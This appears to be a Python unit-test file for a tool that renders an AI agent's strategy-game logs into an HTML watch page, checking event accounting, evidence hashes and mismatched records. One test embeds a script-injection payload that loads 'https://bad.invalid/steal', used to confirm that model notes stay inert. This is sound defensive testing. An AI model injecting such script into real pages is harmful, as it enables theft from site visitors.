#!/usr/bin/env python3
"""Timeline accounting, mismatched evidence and untrusted model-note regressions."""
import copy
import gzip
import hashlib
from html.parser import HTMLParser
import json
from pathlib import Path
from tempfile import TemporaryDirectory
import unittest

from agent_seat_watch import watch_data, write_watch_page


class PageData(HTMLParser):
    def __init__(self):
        super().__init__()
        self.in_data = False
        self.data = ''
        self.scripts = []

    def handle_starttag(self, tag, attrs):
        if tag == 'script':
            self.scripts.append(dict(attrs))
            self.in_data = dict(attrs).get('id') == 'data'

    def handle_endtag(self, tag):
        if tag == 'script':
            self.in_data = False

    def handle_data(self, data):
        if self.in_data:
            self.data += data


def fixture(folder, notes='Save money for the next tank.'):
    initial = dict(game_id='native-game', cycle=0, seconds=0, digest='start',
                   outcome='running', house=0, fog=False,
                   economy=dict(credits=3000, harvesters=1, refineries=1), army={},
                   buildings=[dict(id=1, item=2, name='Const Yard', at=[10, 10])],
                   builders=[dict(item=2, name='Const Yard', options=[dict(item=10, name='Refinery')])],
                   management=dict(events=[]))
    events = [dict(event='produced', id=20, item=31, name='Harvester', cycle=100,
                   at=[11, 11], builder=2, structure=False),
              dict(event='added', id=20, item=31, name='Harvester', cycle=101,
                   at=[11, 11], structure=False),
              dict(event='added', id=21, item=31, name='Harvester', cycle=150,
                   at=[12, 12], structure=False),
              dict(event='added', id=22, item=18, name='Windtrap', cycle=175,
                   at=[12, 10], structure=True),
              dict(event='delivery_departed', id=23, item=27, name='Carryall', cycle=180,
                   at=[12, -1], structure=False),
              dict(event='lost', id=20, item=31, name='Harvester', cycle=190,
                   at=[20, 20], structure=False)]
    final = copy.deepcopy(initial)
    final.update(cycle=200, seconds=3.2, digest='native-final', outcome='won',
                 execution_status='completed', management=dict(events=events),
                 run=dict(reported_model='Sonnet', seed=42, mod='vanilla', opponent='QuantBot hard'))
    rows = [dict(kind='state', turn_id=0, data=initial),
            dict(kind='orders', turn_id=0, data=dict(game_id='native-game', orders=[
                dict(op='plan', builder=1, item=10, at=[15, 15]),
                dict(op='queue', builder=2, item=31)])),
            dict(kind='results', turn_id=0, data=dict(results=[
                dict(ok=True, plan_id=1), dict(ok=False, reason='unit limit reached')])),
            dict(kind='state', turn_id=1, data=final),
            dict(kind='end', turn_id=1, data=final)]
    (folder / 'turns.jsonl').write_text(''.join(json.dumps(row) + '\n' for row in rows))
    (folder / 'score.json').write_text(json.dumps(final))
    (folder / 'model-turns.jsonl').write_text(json.dumps(dict(game_id='native-game', cycle=0, notes=notes)) + '\n')
    return final, rows


class WatchReceipts(unittest.TestCase):
    def test_compressed_recording_uses_real_source_filename_and_hash(self):
        with TemporaryDirectory() as tmp:
            folder = Path(tmp)
            fixture(folder)
            plain = folder / 'turns.jsonl'
            payload = gzip.compress(plain.read_bytes(), mtime=0)
            (folder / 'turns.jsonl.gz').write_bytes(payload)
            plain.unlink()
            data = watch_data(folder)
            self.assertEqual(data['digest'], 'native-final')
            self.assertEqual(data['native_trace'], 'turns.jsonl.gz')
            self.assertEqual(set(data['sources']), {'score.json', 'turns.jsonl.gz'})
            self.assertEqual(data['sources']['turns.jsonl.gz'], hashlib.sha256(payload).hexdigest())

    def test_completions_are_physical_events_not_orders_or_delivery_counters(self):
        with TemporaryDirectory() as tmp:
            folder = Path(tmp)
            fixture(folder)
            data = watch_data(folder)
            self.assertEqual(data['built'], {'Harvester': 1, 'Windtrap': 1})
            self.assertEqual([(e['label'], e['id']) for e in data['events']], [
                ('Unit produced', 20), ('Arrived (not factory production)', 21),
                ('Building completed', 22), ('Lost', 20)])
            self.assertEqual(data['orders'][0]['order']['item'], 10)
            self.assertTrue(data['orders'][0]['result']['ok'])
            self.assertEqual(data['orders'][1]['result']['reason'], 'unit limit reached')
            self.assertEqual(data['events'][0]['cycle'], 100)

    def test_model_notes_are_inert_data_even_when_they_contain_closing_script_tags(self):
        with TemporaryDirectory() as tmp:
            folder = Path(tmp)
            note = '</script><script src="https://bad.invalid/steal"></script>&\u2028'
            fixture(folder, note)
            parser = PageData()
            parser.feed(write_watch_page(folder).read_text())
            self.assertEqual(json.loads(parser.data)['notes'][0]['text'], note)
            self.assertEqual([s.get('src') for s in parser.scripts], [None, None])

    def test_stale_score_is_rejected_instead_of_advertising_a_different_win(self):
        with TemporaryDirectory() as tmp:
            folder = Path(tmp)
            score, _ = fixture(folder)
            score['digest'] = 'other-game-end'
            (folder / 'score.json').write_text(json.dumps(score))
            with self.assertRaisesRegex(ValueError, 'checkpoint'):
                watch_data(folder)

    def test_cross_game_model_notes_are_not_attached_to_the_native_game(self):
        with TemporaryDirectory() as tmp:
            folder = Path(tmp)
            fixture(folder)
            (folder / 'model-turns.jsonl').write_text(json.dumps(dict(game_id='another-game', cycle=0, notes='Won')))
            with self.assertRaisesRegex(ValueError, 'different games'):
                watch_data(folder)

    def test_missing_order_receipts_do_not_become_accepted_orders(self):
        with TemporaryDirectory() as tmp:
            folder = Path(tmp)
            _, rows = fixture(folder)
            rows = [r for r in rows if r['kind'] != 'results']
            (folder / 'turns.jsonl').write_text(''.join(json.dumps(r) + '\n' for r in rows))
            with self.assertRaisesRegex(ValueError, 'no native receipt'):
                watch_data(folder)

    def test_truncated_receipt_batch_does_not_silently_drop_the_rejection(self):
        with TemporaryDirectory() as tmp:
            folder = Path(tmp)
            _, rows = fixture(folder)
            rows[2]['data']['results'].pop()
            (folder / 'turns.jsonl').write_text(''.join(json.dumps(r) + '\n' for r in rows))
            with self.assertRaisesRegex(ValueError, 'lengths differ'):
                watch_data(folder)


if __name__ == '__main__':
    unittest.main()
